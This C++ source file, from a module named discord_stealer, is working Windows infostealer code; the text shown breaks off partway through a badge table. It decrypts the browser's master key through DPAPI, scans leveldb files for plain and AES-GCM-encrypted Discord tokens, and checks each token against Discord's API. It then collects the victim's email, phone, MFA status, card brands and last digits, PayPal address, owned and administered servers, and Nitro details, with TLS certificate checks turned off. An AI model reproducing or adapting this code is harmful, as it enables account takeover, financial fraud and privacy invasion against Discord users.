#include "discord_stealer.h"
#include "discord.h"
#include "utils.h"
#include "config.h"
#include <windows.h>
#include <shlobj.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <iostream>
#include <fstream>
#include <sstream>
#include <regex>
#include <set>
#include <filesystem>
#include <ctime>
#include <map>
#include <vector>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")

namespace discord_stealer {

// Verbose log macro for Discord token scanning
#define DISCORD_LOG_VERBOSE(msg) \
    if (config::ENABLE_VERBOSE_DISCORD_LOG) { \
        std::cout << "[DISCORD-VERBOSE] " << msg << std::endl; \
    }

// ─────────────────────────────────────────────
//  HELPERS: CRYPTO
// ─────────────────────────────────────────────

static std::vector<BYTE> b64_decode(const std::string& s) {
    DWORD len = 0;
    if (!CryptStringToBinaryA(s.c_str(), 0, CRYPT_STRING_BASE64, NULL, &len, NULL, NULL) || len == 0)
        return {};
    std::vector<BYTE> out(len);
    CryptStringToBinaryA(s.c_str(), 0, CRYPT_STRING_BASE64, out.data(), &len, NULL, NULL);
    out.resize(len);
    return out;
}

// Extract master key from Local State file, decrypt via DPAPI
static std::vector<BYTE> get_master_key(const std::string& user_data_root) {
    std::string ls_path = user_data_root + "\\Local State";
    if (!std::filesystem::exists(ls_path)) return {};

    std::ifstream f(ls_path, std::ios::binary);
    if (!f) return {};
    std::string content((std::istreambuf_iterator<char>(f)), {});

    const std::string needle = "\"encrypted_key\":\"";
    auto pos = content.find(needle);
    if (pos == std::string::npos) return {};
    pos += needle.size();
    auto end = content.find('"', pos);
    if (end == std::string::npos) return {};
    std::string b64 = content.substr(pos, end - pos);

    auto raw = b64_decode(b64);
    if (raw.size() < 5) return {};

    // First 5 bytes are "DPAPI" prefix
    DATA_BLOB in_blob, out_blob;
    in_blob.pbData = raw.data() + 5;
    in_blob.cbData = (DWORD)(raw.size() - 5);
    ZeroMemory(&out_blob, sizeof(out_blob));
    if (!CryptUnprotectData(&in_blob, NULL, NULL, NULL, NULL, 0, &out_blob)) return {};
    std::vector<BYTE> key(out_blob.pbData, out_blob.pbData + out_blob.cbData);
    LocalFree(out_blob.pbData);
    return key;
}

// Decrypt an AES-256-GCM encrypted token value
// Format (after base64 decode): [3 byte header "v10"] [12 byte nonce] [ciphertext...] [16 byte tag]
static std::string aes_gcm_decrypt(const std::string& encrypted_value, const std::vector<BYTE>& key) {
    if (key.empty()) return "";
    if (encrypted_value.substr(0, 12) != "dQw4w9WgXcQ:") return "";

    std::string b64_part = encrypted_value.substr(12);
    // Trim whitespace that may have been captured
    while (!b64_part.empty() && (b64_part.back() == ' ' || b64_part.back() == '\r' || b64_part.back() == '\n' || b64_part.back() == '\0'))
        b64_part.pop_back();

    auto raw = b64_decode(b64_part);
    // raw[0..2] = version tag (e.g., "v10"), raw[3..14] = nonce (12 bytes), raw[15..n-17] = cipher, raw[n-16..n-1] = tag
    if (raw.size() < 3 + 12 + 1 + 16) return "";

    std::vector<BYTE> nonce(raw.begin() + 3, raw.begin() + 15);
    std::vector<BYTE> ciphertext(raw.begin() + 15, raw.end() - 16);
    std::vector<BYTE> tag(raw.end() - 16, raw.end());

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;

    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0))) return "";
    if (!BCRYPT_SUCCESS(BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
        (PBYTE)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0))) {
        BCryptCloseAlgorithmProvider(hAlg, 0); return "";
    }
    if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0,
        (PBYTE)key.data(), (ULONG)key.size(), 0))) {
        BCryptCloseAlgorithmProvider(hAlg, 0); return "";
    }

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce    = nonce.data();
    authInfo.cbNonce    = (ULONG)nonce.size();
    authInfo.pbTag      = tag.data();
    authInfo.cbTag      = (ULONG)tag.size();

    ULONG cbResult = 0;
    std::vector<BYTE> plaintext(ciphertext.size());
    NTSTATUS status = BCryptDecrypt(hKey, ciphertext.data(), (ULONG)ciphertext.size(),
        &authInfo, NULL, 0, plaintext.data(), (ULONG)plaintext.size(), &cbResult, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (!BCRYPT_SUCCESS(status)) return "";
    return std::string(plaintext.begin(), plaintext.begin() + cbResult);
}

// ─────────────────────────────────────────────
//  HELPERS: FILE READING (bypass browser lock)
// ─────────────────────────────────────────────

static std::string read_locked_file(const std::string& path) {
    HANDLE h = CreateFileA(path.c_str(), GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return "";

    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart == 0 || sz.QuadPart > 50 * 1024 * 1024) {
        CloseHandle(h); return "";
    }

    std::string content((size_t)sz.QuadPart, '\0');
    DWORD read = 0;
    ReadFile(h, &content[0], (DWORD)sz.QuadPart, &read, NULL);
    CloseHandle(h);
    content.resize(read);
    return content;
}

// ─────────────────────────────────────────────
//  HELPERS: HTTP (WinHTTP direct, for Discord API)
// ─────────────────────────────────────────────

static std::string discord_api_get(const std::string& path, const std::string& token) {
    // Use automatic proxy detection for better compatibility
    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
        WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        // Fallback to default proxy if automatic fails
        hSession = WinHttpOpen(
            L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
            WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession) {
            std::cout << "[DEBUG] discord_api_get: WinHttpOpen failed" << std::endl;
            return "";
        }
    }

    // Set timeouts (15 seconds for connect, 30 seconds for send/receive)
    WinHttpSetTimeouts(hSession, 15000, 30000, 30000, 30000);

    HINTERNET hConnect = WinHttpConnect(hSession, L"discord.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) {
        std::cout << "[DEBUG] discord_api_get: WinHttpConnect failed" << std::endl;
        WinHttpCloseHandle(hSession);
        return "";
    }

    std::wstring wpath(path.begin(), path.end());
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", wpath.c_str(),
        NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        std::cout << "[DEBUG] discord_api_get: WinHttpOpenRequest failed" << std::endl;
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return "";
    }

    // Disable SSL errors (important on some systems)
    DWORD secFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                     SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &secFlags, sizeof(secFlags));

    // Add necessary headers
    std::wstring auth_header = L"Authorization: " + std::wstring(token.begin(), token.end()) + L"\r\n";
    auth_header += L"Content-Type: application/json\r\n";
    // Add User-Agent header (some proxies require it)
    auth_header += L"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36\r\n";
    WinHttpAddRequestHeaders(hRequest, auth_header.c_str(), (DWORD)auth_header.size(),
        WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

    std::string result;
    DWORD status_code = 0;
    DWORD lastError = 0;
    if (WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0)) {
        if (WinHttpReceiveResponse(hRequest, NULL)) {
            DWORD size = sizeof(status_code);
            WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                               WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &size, WINHTTP_NO_HEADER_INDEX);
            
            DWORD dwSize = 0;
            do {
                if (!WinHttpQueryDataAvailable(hRequest, &dwSize) || dwSize == 0) break;
                std::vector<char> buf(dwSize);
                DWORD dwDownloaded = 0;
                if (WinHttpReadData(hRequest, buf.data(), dwSize, &dwDownloaded))
                    result.append(buf.data(), dwDownloaded);
            } while (dwSize > 0);
            
            std::cout << "[DEBUG] discord_api_get: Status code " << status_code 
                      << " for path " << path << " (response size: " << result.size() << ")" << std::endl;
            if (!result.empty() && result.size() < 200) {
                std::cout << "[DEBUG] Response content: " << result << std::endl;
            }
        } else {
            lastError = GetLastError();
            std::cout << "[DEBUG] discord_api_get: WinHttpReceiveResponse failed, error: " << lastError << std::endl;
        }
    } else {
        lastError = GetLastError();
        std::cout << "[DEBUG] discord_api_get: WinHttpSendRequest failed, error: " << lastError << std::endl;
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    if (status_code == 401 || status_code == 403) {
        std::cout << "[DEBUG] Token rejected by Discord API (status " << status_code << ")" << std::endl;
    }
    
    return result;
}

// ─────────────────────────────────────────────
//  HELPERS: TOKEN DISCOVERY
// ─────────────────────────────────────────────

static void extract_tokens_from_content(const std::string& content,
                                         const std::vector<BYTE>& key,
                                         std::set<std::string>& out) {
    size_t before = out.size();
    
    // Pattern 1: Standard token (24.6.27 or 24.6.38 format)
    {
        std::regex re(R"([\w-]{24,26}\.[\w-]{6}\.[\w-]{27,38})");
        auto it  = std::sregex_iterator(content.begin(), content.end(), re);
        auto end = std::sregex_iterator();
        for (; it != end; ++it) {
            std::string token = it->str();
            out.insert(token);
            std::cout << "[DEBUG] Found standard token: " << token.substr(0, 10) << "..." << std::endl;
        }
    }

    // Pattern 2: MFA token
    {
        std::regex re(R"(mfa\.[\w-]{84})");
        auto it  = std::sregex_iterator(content.begin(), content.end(), re);
        auto end = std::sregex_iterator();
        for (; it != end; ++it) {
            std::string token = it->str();
            out.insert(token);
            std::cout << "[DEBUG] Found MFA token: " << token.substr(0, 10) << "..." << std::endl;
        }
    }

    // Pattern 3: Encrypted token (modern Chrome/Edge/Brave)
    if (!key.empty()) {
        std::regex re(R"(dQw4w9WgXcQ:[A-Za-z0-9+/=]+)");
        auto it  = std::sregex_iterator(content.begin(), content.end(), re);
        auto end = std::sregex_iterator();
        for (; it != end; ++it) {
            std::string enc = it->str();
            std::string dec = aes_gcm_decrypt(enc, key);
            if (!dec.empty()) {
                std::cout << "[DEBUG] Decrypted encrypted token successfully: " << dec.substr(0, 10) << "..." << std::endl;
                out.insert(dec);
            } else {
                std::cout << "[DEBUG] Failed to decrypt encrypted token: " << enc.substr(0, 20) << "..." << std::endl;
            }
        }
    }
    
    size_t after = out.size();
    if (after > before) {
        std::cout << "[DEBUG] extract_tokens_from_content: Found " << (after - before) << " new token(s)" << std::endl;
    }
}

static void scan_leveldb(const std::string& dir, const std::vector<BYTE>& key,
                          std::set<std::string>& out) {
    if (!std::filesystem::exists(dir)) return;
    try {
        for (const auto& entry : std::filesystem::recursive_directory_iterator(dir,
                std::filesystem::directory_options::skip_permission_denied)) {
            if (!entry.is_regular_file()) continue;
            auto ext = entry.path().extension().string();
            if (ext != ".log" && ext != ".ldb") continue;
            std::string content = read_locked_file(entry.path().string());
            if (!content.empty())
                extract_tokens_from_content(content, key, out);
        }
    } catch (...) {}
}

// ─────────────────────────────────────────────
//  HELPERS: JSON PARSING
// ─────────────────────────────────────────────

// Decode \uXXXX sequences in a JSON string value to UTF-8
static std::string decode_unicode(const std::string& s) {
    std::string result;
    result.reserve(s.size());
    for (size_t i = 0; i < s.size(); i++) {
        if (s[i] == '\\' && i + 5 < s.size() && s[i+1] == 'u') {
            std::string hex = s.substr(i+2, 4);
            bool valid = true;
            for (char c : hex) if (!isxdigit((unsigned char)c)) { valid = false; break; }
            if (valid) {
                uint32_t cp = (uint32_t)std::stoul(hex, nullptr, 16);
                if (cp < 0x80) {
                    result += (char)cp;
                } else if (cp < 0x800) {
                    result += (char)(0xC0 | (cp >> 6));
                    result += (char)(0x80 | (cp & 0x3F));
                } else {
                    result += (char)(0xE0 | (cp >> 12));
                    result += (char)(0x80 | ((cp >> 6) & 0x3F));
                    result += (char)(0x80 | (cp & 0x3F));
                }
                i += 5;
                continue;
            }
        }
        if (s[i] == '\\' && i + 1 < s.size()) {
            // Handle common escape sequences
            char next = s[i+1];
            if      (next == 'n')  { result += '\n'; i++; continue; }
            else if (next == 't')  { result += '\t'; i++; continue; }
            else if (next == 'r')  { result += '\r'; i++; continue; }
            else if (next == '\\') { result += '\\'; i++; continue; }
            else if (next == '"')  { result += '"';  i++; continue; }
        }
        result += s[i];
    }
    return result;
}

static std::string json_str(const std::string& json, const std::string& key) {
    std::string needle = "\"" + key + "\":";
    auto pos = json.find(needle);
    if (pos == std::string::npos) return "";
    pos += needle.size();
    while (pos < json.size() && (json[pos] == ' ')) pos++;
    if (pos >= json.size()) return "";
    if (json[pos] == '"') {
        pos++;
        // Find closing quote, skip escaped quotes
        std::string raw;
        while (pos < json.size() && json[pos] != '"') {
            if (json[pos] == '\\' && pos+1 < json.size()) {
                raw += json[pos];
                raw += json[pos+1];
                pos += 2;
            } else {
                raw += json[pos++];
            }
        }
        return decode_unicode(raw);
    } else {
        auto end = json.find_first_of(",}\n", pos);
        std::string val = json.substr(pos, end == std::string::npos ? std::string::npos : end - pos);
        // Trim whitespace
        while (!val.empty() && (val.back() == ' ' || val.back() == '\r')) val.pop_back();
        return val;
    }
}

static std::string snowflake_to_date(const std::string& id) {
    try {
        uint64_t snowflake = std::stoull(id);
        uint64_t ms = (snowflake >> 22) + 1420070400000ULL;
        time_t t = (time_t)(ms / 1000);
        struct tm* tm_info = gmtime(&t);
        char buf[32];
        strftime(buf, sizeof(buf), "%Y-%m-%d", tm_info);
        return buf;
    } catch (...) { return "Unknown"; }
}

// ─────────────────────────────────────────────
//  TOKEN VALIDATION & CAPTURE
// ─────────────────────────────────────────────

static bool is_valid_token(const std::string& token) {
    std::string resp = discord_api_get("/api/v10/users/@me", token);
    if (resp.empty()) {
        std::cout << "[DEBUG] Validation: empty response." << std::endl;
        // Alternative endpoint deneyelim
        resp = discord_api_get("/api/v9/users/@me", token);
        if (resp.empty()) {
            std::cout << "[DEBUG] Validation: both v10 and v9 endpoints failed." << std::endl;
            return false;
        }
    }
    // A valid response has "id":
    if (resp.find("\"id\"") != std::string::npos) {
        std::cout << "[DEBUG] Validation: token is VALID." << std::endl;
        return true;
    }
    std::cout << "[DEBUG] Validation: rejected. Response: " << resp.substr(0, 80) << std::endl;
    return false;
}

static std::string capture_details(const std::string& token) {
    // ── 1. User @me
    auto me = discord_api_get("/api/v10/users/@me", token);
    if (me.find("\"id\"") == std::string::npos) return "";

    std::string uname   = json_str(me, "username");
    std::string uid     = json_str(me, "id");
    std::string disc    = json_str(me, "discriminator");
    std::string email   = json_str(me, "email");
    std::string phone   = json_str(me, "phone");
    std::string mfa_raw = json_str(me, "mfa_enabled");
    std::string locale  = json_str(me, "locale");

    // ── Flags: use int64_t to prevent 32-bit overflow (public_flags can be very large)
    int64_t flags_raw = 0;
    try { flags_raw = std::stoll(json_str(me, "flags")); } catch (...) {}
    int64_t pub_flags_raw = 0;
    try { pub_flags_raw = std::stoll(json_str(me, "public_flags")); } catch (...) {}
    int64_t all_flags = flags_raw | pub_flags_raw;
    int premium_type = 0;
    try { premium_type = std::stoi(json_str(me, "premium_type")); } catch (...) {}

    // Debug: show raw values so we know what Discord returned
    std::cout << "[DEBUG] flags=" << flags_raw << " public_flags=" << pub_flags_raw
              << " all_flags=" << all_flags << " premium_type=" << premium_type << std::endl;

    // ── Nitro type label
    std::string nitro_type;
    switch (premium_type) {
        case 1: nitro_type = "Nitro Classic";  break;
        case 2: nitro_type = "Nitro";          break;
        case 3: nitro_type = "Nitro Basic";    break;
        default: nitro_type = "None";          break;
    }

    // ── Badges: will be populated from profile API (most accurate source)
    // We keep public_flags as fallback only
    std::string badges_str;

    // ── MFA: get detailed info
    std::string mfa_detail;
    if (mfa_raw == "true") {
        mfa_detail = "Enabled";
        auto backup = discord_api_get("/api/v10/users/@me/mfa/codes-verification", token);
        if (backup.find("code") != std::string::npos || backup.find("nonce") != std::string::npos)
            mfa_detail += " (Auth App)";
        if (!phone.empty() && phone != "null")
            mfa_detail += " + SMS";
    } else {
        mfa_detail = "Disabled";
    }

    // ── Billing payment sources (cards/paypal)
    auto billing = discord_api_get("/api/v10/users/@me/billing/payment-sources", token);
    std::string billing_str;
    if (!billing.empty() && billing.size() > 5 && billing.find("type") != std::string::npos) {
        size_t p = 0;
        while ((p = billing.find("{", p)) != std::string::npos) {
            std::string chunk = billing.substr(p);
            std::string type_s  = json_str(chunk, "type");
            std::string brand   = json_str(chunk, "brand");
            std::string last4   = json_str(chunk, "last_4");
            std::string email_b = json_str(chunk, "email");
            std::string brand_lc = brand;
            for (char& c : brand_lc) c = (char)tolower((unsigned char)c);
            if (!type_s.empty()) {
                if (type_s == "1") {
                    std::string brand_emoji;
                    if      (brand_lc == "visa")       brand_emoji = "\xF0\x9F\x9F\xA6"; // 🟦
                    else if (brand_lc == "mastercard") brand_emoji = "\xF0\x9F\x94\xB4\xF0\x9F\x9F\xA0"; // 🔴🟠
                    else if (brand_lc == "amex" || brand_lc == "american express")
                                                       brand_emoji = "\xF0\x9F\x9F\xA6";
                    else if (brand_lc == "discover")   brand_emoji = "\xF0\x9F\x9F\xA7";
                    else                               brand_emoji = "<:cards:1413230537958625330>";
                    billing_str += brand_emoji + " " + brand
                                + (last4.empty() ? "" : " ****" + last4) + "\n";
                } else if (type_s == "2") {
                    billing_str += "\xF0\x9F\x85\xBF\xEF\xB8\x8F PayPal"
                                + (email_b.empty() ? "" : " (" + email_b + ")") + "\n";
                }
            }
            size_t next = billing.find("}", p);
            p = (next == std::string::npos) ? billing.size() : next + 1;
        }
    }
    if (billing_str.empty()) billing_str = "None";

    // ── Guilds: owned + admin
    auto guilds_raw = discord_api_get("/api/v10/users/@me/guilds", token);
    std::vector<std::string> owned_guilds, admin_guilds;
    if (!guilds_raw.empty() && guilds_raw.size() > 5) {
        size_t p = 0;
        while ((p = guilds_raw.find("{", p)) != std::string::npos) {
            int depth = 0;
            size_t obj_end = p;
            for (size_t i = p; i < guilds_raw.size(); i++) {
                if (guilds_raw[i] == '{') depth++;
                else if (guilds_raw[i] == '}') { depth--; if (depth == 0) { obj_end = i; break; } }
            }
            std::string obj = guilds_raw.substr(p, obj_end - p + 1);
            std::string gname  = json_str(obj, "name");
            std::string gowner = json_str(obj, "owner");
            std::string gperms = json_str(obj, "permissions");
            if (!gname.empty()) {
                if (gowner == "true") owned_guilds.push_back(gname);
                else { try { if (std::stoull(gperms) & 0x8ULL) admin_guilds.push_back(gname); } catch (...) {} }
            }
            p = obj_end + 1;
        }
    }

    std::string owned_str, admin_str;
    for (size_t i = 0; i < std::min(owned_guilds.size(), (size_t)10); i++)
        owned_str += "<a:crown2:1413222572090331337> " + owned_guilds[i] + "\n";
    for (size_t i = 0; i < std::min(admin_guilds.size(), (size_t)10); i++)
        admin_str += "<:idcard:1413222293869432882> " + admin_guilds[i] + "\n";
    if (owned_str.empty()) owned_str = "None\n";
    if (admin_str.empty()) admin_str = "None\n";

    // ── Subscriptions: use created_at vs NOW for how long user has had Nitro
    auto subs = discord_api_get("/api/v10/users/@me/billing/subscriptions", token);
    int nitro_months = 0;
    std::string nitro_emoji_duration = "<:discord_nitro:1387742494610952194>";

    if (!subs.empty() && subs.size() > 5 && subs != "[]") {
        // Parse created_at (when Nitro subscription started)
        std::string created_at_str = json_str(subs, "created_at");
        // Get current time
        time_t now = time(nullptr);
        struct tm* now_tm = gmtime(&now);
        int cy = now_tm->tm_year + 1900;
        int cm = now_tm->tm_mon + 1;
        // Parse created_at year/month
        int sy = 0, sm = 0;
        if (created_at_str.size() >= 7) {
            try { sy = std::stoi(created_at_str.substr(0, 4)); } catch (...) {}
            try { sm = std::stoi(created_at_str.substr(5, 2)); } catch (...) {}
        }
        std::cout << "[DEBUG] sub_created=" << created_at_str.substr(0, 10)
                  << " now=" << cy << "-" << cm
                  << " months_active=" << ((cy*12+cm)-(sy*12+sm)) << std::endl;
        if (sy > 0) {
            nitro_months = (cy * 12 + cm) - (sy * 12 + sm);
            if (nitro_months < 1) nitro_months = 1;
        }

        // Map to emoji from user's nitro_and_boost set
        if      (nitro_months <= 1)  nitro_emoji_duration = "<:boost1month:1387742464202379324>";
        else if (nitro_months == 2)  nitro_emoji_duration = "<:2monthsboostnitro:1387742437723602975>";
        else if (nitro_months <= 3)  nitro_emoji_duration = "<:nitro_boost_3_months:1387742527339102338>";
        else if (nitro_months <= 6)  nitro_emoji_duration = "<:6months_boost:1387742439477088287>";
        else if (nitro_months <= 9)  nitro_emoji_duration = "<:nitro_boost_9_months:1387742529289457674>";
        else if (nitro_months <= 12) nitro_emoji_duration = "<:12monthsboostnitro:1387742435769061417>";
        else if (nitro_months <= 15) nitro_emoji_duration = "<:boost15month:1387742462629511270>";
        else if (nitro_months <= 18) nitro_emoji_duration = "<:nitro_boost_18_months:1387742525699260538>";
        else                         nitro_emoji_duration = "<:24_months:1387742436742139974>";
    }

    // Nitro label: emoji + type name + month count
    std::string nitro_str;
    if (premium_type > 0) {
        std::string dur_label = (nitro_months > 0)
            ? " (" + std::to_string(nitro_months) + " Month" + (nitro_months > 1 ? "s" : "") + ")"
            : "";
        nitro_str = nitro_emoji_duration + " " + nitro_type + dur_label;
    } else {
        nitro_str = "None";
    }

    // ── BADGES: Combined approach - use ALL sources together to never miss any badge
    // Source 1: public_flags bitmask (always reliable for flag-based badges)
    // Source 2: profile API badges array (catches Nitro, Booster, Legacy Username, tenure badges)
    // Source 3: premium_type field (Nitro subscriber badge)
    
    std::set<std::string> added_emojis;  // prevent duplicate badges
    auto add_badge = [&](const std::string& emoji) {
        if (added_emojis.find(emoji) == added_emojis.end()) {
            badges_str += emoji + " ";
            added_emojis.insert(emoji);
        }
    };

    // ── SOURCE 1: public_flags bitmask (most reliable for standard badges)
    std::cout << "[DEBUG] flags=" << flags_raw << " public_flags=" << pub_flags_raw
              << " all_flags=" << all_flags << " premium_type=" << premium_type << std::endl;
              
    if (all_flags & (1LL<<0))   add_badge("<:discord_employee:1387742493046734979>");    // Staff
    if (all_flags & (1LL<<1))   add_badge("<:partnered_server_owner:1387742553394253834>"); // Partner
    if (all_flags & (1LL<<2))   add_badge("<:hypesquad_events:1387742522545279056>");     // HypeSquad Events
    if (all_flags & (1LL<<3))   add_badge("<:bughunter:1387742487690612887>");             // Bug Hunter 1
    if (all_flags & (1LL<<6))   add_badge("<:bravery:1387742465544687707>");               // HypeSquad Bravery
    if (all_flags & (1LL<<7))   add_badge("<:brilliance:1387742466697990285>");            // HypeSquad Brilliance
    if (all_flags & (1LL<<8))   add_badge("<:balance:1387742461014573058>");               // HypeSquad Balance
    if (all_flags & (1LL<<9))   add_badge("<:early_supporter:1387742496796315779>");       // Early Supporter
    if (all_flags & (1LL<<14))  add_badge("<:bughuntergold:1387742489338970123>");          // Bug Hunter 2
    if (all_flags & (1LL<<17))  add_badge("<:early_verified_bot_developer:1387742498226573342>"); // Verified Dev
    if (all_flags & (1LL<<18))  add_badge("<:moderatorprogramsalumni:1387742524105429032>"); // Mod Alumni
    if (all_flags & (1LL<<22))  add_badge("<:active_developer:1387742440697368606>");       // Active Developer

    // ── SOURCE 2: Profile API badges[] array (catches Nitro, Booster, Legacy, tenure badges)
    auto profile = discord_api_get("/api/v9/users/" + uid + "/profile?with_mutual_guilds=false&with_mutual_friends_count=false", token);
    std::cout << "[DEBUG] Profile API response (first 500): " << profile.substr(0, 500) << std::endl;

    if (!profile.empty() && profile.find("\"badges\"") != std::string::npos) {
        // Badge ID -> emoji mapping (profile API uses these string IDs)
        struct BM { const char* id; const char* emoji; };
        BM bmap[] = {
            // Core badges (in case public_flags missed any)
            {"staff",                              "<:discord_employee:1387742493046734979>"},
            {"partner",                            "<:partnered_server_owner:1387742553394253834>"},
            {"hypesquad",                          "<:hypesquad_events:1387742522545279056>"},
            {"hypesquad_events",                   "<:hypesquad_events:1387742522545279056>"},
            {"bug_hunter_level_1",                 "<:bughunter:1387742487690612887>"},
            {"bug_hunter_level_2",                 "<:bughuntergold:1387742489338970123>"},
            {"early_supporter",                    "<:early_supporter:1387742496796315779>"},
            {"active_developer",                   "<:active_developer:1387742440697368606>"},
            // HypeSquad houses (both naming styles)
            {"hypesquad_house_1",                  "<:bravery:1387742465544687707>"},
            {"hypesquad_house_2",                  "<:brilliance:1387742466697990285>"},
            {"hypesquad_house_3",                  "<:balance:1387742461014573058>"},
            {"hypesquad_bravery",                  "<:bravery:1387742465544687707>"},
            {"hypesquad_brilliance",               "<:brilliance:1387742466697990285>"},
            {"hypesquad_balance",                  "<:balance:1387742461014573058>"},
            {"hypesquad_online_house_1",           "<:bravery:1387742465544687707>"},
            {"hypesquad_online_house_2",           "<:brilliance:1387742466697990285>"},
            {"hypesquad_online_house_3",           "<:balance:1387742461014573058>"},
            // Verified dev / moderator (both naming styles)
            {"verified_developer",                 "<:early_verified_bot_developer:1387742498226573342>"},
            {"early_verified_bot_developer",       "<:early_verified_bot_developer:1387742498226573342>"},
            {"certified_moderator",                "<:moderatorprogramsalumni:1387742524105429032>"},
            {"moderator_programs_alumni",           "<:moderatorprogramsalumni:1387742524105429032>"},
            // Nitro & Booster (NOT in public_flags - only from profile API)
            {"premium",                            "<:discord_nitro:1387742494610952194>"},
            {"nitro",                              "<:discord_nitro:1387742494610952194>"},
            {"nitro_subscriber",                   "<:discord_nitro:1387742494610952194>"},
            {"guild_booster",                      "<:booster:1387742463635673118>"},
            {"server_booster",                     "<:booster:1387742463635673118>"},
            // Guild booster level variants (Discord returns these)
            {"guild_booster_lvl1",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl2",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl3",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl4",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl5",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl6",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl7",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl8",                 "<:booster:1387742463635673118>"},
            {"guild_booster_lvl9",                 "<:booster:1387742463635673118>"},
            // Legacy username
            {"legacy_username",                    "<:oldusername:1387742549225115680>"},
            // Nitro tenure badges
            {"premium_tenure_1_month",             "<:boost1month:1387742464202379324>"},
            {"premium_tenure_2_months",            "<:2monthsboostnitro:1387742437723602975>"},
            {"premium_tenure_3_months",            "<:nitro_boost_3_months:1387742527339102338>"},
            {"premium_tenure_6_months",            "<:6months_boost:1387742439477088287>"},
            {"premium_tenure_9_months",            "<:nitro_boost_9_months:1387742529289457674>"},
            {"premium_tenure_12_months",           "<:12monthsboostnitro:1387742435769061417>"},
            {"premium_tenure_15_months",           "<:boost15month:1387742462629511270>"},
            {"premium_tenure_18_months",           "<:nitro_boost_18_months:1387742525699260538>"},
            {"premium_tenure_24_months",           "<:24_months:1387742436742139974>"},
            {"premium_tenure_1_month_v2",          "<:boost1month:1387742464202379324>"},
            {"premium_tenure_2_months_v2",         "<:2monthsboostnitro:1387742437723602975>"},
            {"premium_tenure_3_months_v2",         "<:nitro_boost_3_months:1387742527339102338>"},
            {"premium_tenure_6_months_v2",         "<:6months_boost:1387742439477088287>"},
            {"premium_tenure_9_months_v2",         "<:nitro_boost_9_months:1387742529289457674>"},
            {"premium_tenure_12_months_v2",        "<:12monthsboostnitro:1387742435769061417>"},
            {"premium_tenure_15_months_v2",        "<:boost15month:1387742462629511270>"},
            {"premium_tenure_18_months_v2",        "<:nitro_boost_18_months:1387742525699260538>"},
            {"premium_tenure_24_months_v2",        "<:24_months:1387742436742139974>"},
            // Guild booster tenure
            {"guild_booster_tenure_1_month",       "<:boost1month:1387742464202379324>"},
            {"guild_booster_tenure_2_months",      "<:2monthsboostnitro:1387742437723602975>"},
            {"guild_booster_tenure_3_months",      "<:nitro_boost_3_months:1387742527339102338>"},
            {"guild_booster_tenure_6_months",      "<:6months_boost:1387742439477088287>"},
            {"guild_booster_tenure_9_months",      "<:nitro_boost_9_months:1387742529289457674>"},
            {"guild_booster_tenure_12_months",     "<:12monthsboostnitro:1387742435769061417>"},
            {"guild_booster_tenure_15_months",     "<:boost15month:1387742462629511270>"},
            {"guild_booster_tenure_18_months",     "<:nitro_boost_18_months:1387742525699260538>"},
            {"guild_booster_tenure_24_months",     "<:24_months:1387742436742139974>"},
            // Quest & Orbs badges (exact IDs from Discord profile API)
            {"quest_completed",                    "\xF0\x9F\x8E\xAE"},       // 🎮
